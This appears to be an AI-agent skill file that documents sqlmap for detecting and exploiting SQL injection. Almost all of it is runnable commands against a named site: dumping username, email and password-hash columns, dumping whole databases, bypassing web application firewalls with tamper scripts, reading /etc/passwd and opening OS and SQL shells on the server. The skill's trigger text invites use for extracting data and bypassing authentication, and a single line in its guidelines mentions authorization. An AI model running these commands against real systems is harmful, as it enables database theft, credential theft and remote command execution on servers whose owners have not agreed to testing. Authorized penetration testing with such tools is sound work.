---
name: sqlmap
name_ar: "أداة sqlmap"
description: >-
  Detect and exploit SQL injection with sqlmap. Use when a user asks to test for
  SQL injection, extract database contents, bypass authentication via SQLi,
  automate injection testing, or dump database schemas.
author: terminal-skills
version: 1.1.0
license: Apache-2.0
category: data
category_name: Data Analysis
category_name_zh: 数据分析
category_name_ar: "تحليل البيانات"
tags:
  - sqlmap
  - sql-injection
  - penetration-testing
  - database
  - web-security
examples:
  - Use sqlmap for this task
  - Help me apply sqlmap to my current project
name_zh: "sqlmap SQL 注入检测"
description_ar: "اكتشف واستغل حقن SQL باستخدام sqlmap. استخدمه عندما يطلب المستخدم اختبار حقن SQL، أو استخراج محتويات قاعدة البيانات، أو تجاوز المصادقة عبر SQLi، أو أتمتة اختبار الحقن، أو تفريغ مخططات قواعد البيانات."
description_zh: >-
  sqlmap 自动检测并利用 SQL 注入漏洞，支持 MySQL、PostgreSQL、MSSQL、Oracle、SQLite 等数据库与多种注入技术，可枚举数据库、导出表数据、读写服务器文件并通过注入执行系统命令。
examples_zh:
  - "帮我确认登录表单的 username 参数是否存在 SQL 注入，并导出 users 表"
  - "用 sqlmap 爬取整个站点，检查所有表单和参数是否有注入点"
examples_ar:
  - "استخدم أداة sqlmap لهذه المهمة"
  - "ساعدني في تطبيق أداة sqlmap على مشروعي الحالي"
---

# sqlmap

## Overview

sqlmap automates SQL injection detection and exploitation. It supports all major databases (MySQL, PostgreSQL, MSSQL, Oracle, SQLite), all injection techniques (boolean-blind, time-blind, error-based, UNION, stacked queries), and can extract entire databases, read/write files on the server, and execute OS commands through SQL injection.

## Instructions

### Step 1: Basic Detection

```bash
# Test a URL parameter for SQL injection
sqlmap -u "https://portal.cedarview-rentals.com/products?id=1" --batch
# --batch: use defaults for all prompts (non-interactive)

# Test POST parameters
sqlmap -u "https://portal.cedarview-rentals.com/login" \
  --data="username=admin&password=test" \
  --batch

# Test with cookies and headers (authenticated sessions)
sqlmap -u "https://portal.cedarview-rentals.com/api/user?id=1" \
  --cookie="session=abc123" \
  --headers="Authorization: Bearer eyJ..." \
  --batch

# Specify which parameter to test
sqlmap -u "https://portal.cedarview-rentals.com/search?q=test&category=1&page=1" \
  -p "category" \
  --batch
```

### Step 2: Database Enumeration

```bash
# List all databases
sqlmap -u "https://portal.cedarview-rentals.com/products?id=1" --dbs --batch

# List tables in a database
sqlmap -u "https://portal.cedarview-rentals.com/products?id=1" \
  -D webapp_db --tables --batch

# List columns in a table
sqlmap -u "https://portal.cedarview-rentals.com/products?id=1" \
  -D webapp_db -T users --columns --batch

# Dump specific columns (e.g., credentials)
sqlmap -u "https://portal.cedarview-rentals.com/products?id=1" \
  -D webapp_db -T users -C "username,email,password_hash" --dump --batch

# Dump everything (use cautiously)
sqlmap -u "https://portal.cedarview-rentals.com/products?id=1" \
  -D webapp_db --dump-all --batch
```

### Step 3: Advanced Techniques

```bash
# Specify injection technique
sqlmap -u "https://portal.cedarview-rentals.com/products?id=1" \
  --technique=BT --batch
# B: Boolean-blind, T: Time-blind, E: Error-based
# U: UNION, S: Stacked queries, Q: Inline queries

# Tamper scripts for WAF bypass
sqlmap -u "https://portal.cedarview-rentals.com/products?id=1" \
  --tamper=space2comment,between,randomcase \
  --random-agent --batch
# space2comment: replaces spaces with /**/
# between: replaces > with NOT BETWEEN 0 AND
# randomcase: randomizes keyword case

# Test REST API JSON parameters (sqlmap auto-detects JSON in --data)
sqlmap -u "https://portal.cedarview-rentals.com/api/search" \
  --data='{"query":"test","limit":10}' \
  -p "query" --batch
# If auto-detection misses the field, mark it explicitly with an asterisk instead of -p:
#   --data='{"query":"test*","limit":10}'

# Level and risk increase (deeper testing)
sqlmap -u "https://portal.cedarview-rentals.com/products?id=1" \
  --level=5 --risk=3 --batch
# level 5: tests cookies, User-Agent, Referer, all params
# risk 3: includes heavy time-blind and OR-based tests
```

### Step 4: Post-Exploitation

```bash
# Read files from server (if DB user has FILE privilege)
sqlmap -u "https://portal.cedarview-rentals.com/products?id=1" \
  --file-read="/etc/passwd" --batch

# Get an OS shell (stacked queries + privileges needed)
sqlmap -u "https://portal.cedarview-rentals.com/products?id=1" \
  --os-shell --batch

# Get a SQL shell
sqlmap -u "https://portal.cedarview-rentals.com/products?id=1" \
  --sql-shell --batch

# Check current DB user and privileges
sqlmap -u "https://portal.cedarview-rentals.com/products?id=1" \
  --current-user --current-db --is-dba --batch
```

### Step 5: Crawl and Test Entire Application

```bash
# Crawl the site and test all found parameters
sqlmap -u "https://portal.cedarview-rentals.com/" \
  --crawl=3 --batch --forms
# --crawl=3: follow links up to depth 3
# --forms: test HTML form parameters too

# Use a Burp/ZAP request file
sqlmap -r captured-request.txt --batch
# captured-request.txt is a raw HTTP request file
```

## Examples

### Example 1: Confirm and dump a suspected injection on a login form

Request: "I think the login form at portal.cedarview-rentals.com/login is vulnerable. Confirm it and show me what's in the users table."

```bash
sqlmap -u "https://portal.cedarview-rentals.com/login" \
  --data="username=admin&password=test" \
  --batch

# Once a parameter comes back injectable:
sqlmap -u "https://portal.cedarview-rentals.com/login" \
  --data="username=admin&password=test" \
  -D cedarview_app -T users -C "username,email,password_hash" \
  --dump --batch
```

Result: sqlmap reports the `username` parameter is injectable (boolean-blind), prints the back-end DBMS it fingerprinted (e.g. MySQL 8), and `--dump` prints the three requested columns as a table, saved under `~/.local/share/sqlmap/output/portal.cedarview-rentals.com/dump/` for later review.

### Example 2: Test every parameter sqlmap can find on a site

Request: "Crawl the whole site and tell me if anything is injectable, including the HTML forms."

```bash
sqlmap -u "https://portal.cedarview-rentals.com/" \
  --crawl=3 --forms --batch --level=2 --risk=1
```

Result: sqlmap spiders links up to 3 levels deep, extracts every GET parameter and HTML form field it finds, tests each one, and prints a summary table at the end listing every URL/parameter pair and whether it was found injectable — with no interactive prompts because of `--batch`.

## Guidelines

- **Always have written authorization.** SQL injection testing against unauthorized targets is illegal.
- Start with `--batch --level=1 --risk=1` (defaults). Increase level/risk only if needed.
- `--batch` mode is essential for automation — prevents interactive prompts.
- Time-blind injection is slow. Use `--threads=10` to speed up extraction.
- Tamper scripts bypass WAFs. Common: `space2comment`, `between`, `charencode`, `randomcase`.
- Use `-r request.txt` with Burp Suite exported requests for complex auth flows.
- `--dump` extracts data. In a real pentest, dump only what proves the vulnerability — not the entire database.
- sqlmap auto-detects the DBMS. Use `--dbms=mysql` to skip detection (faster).
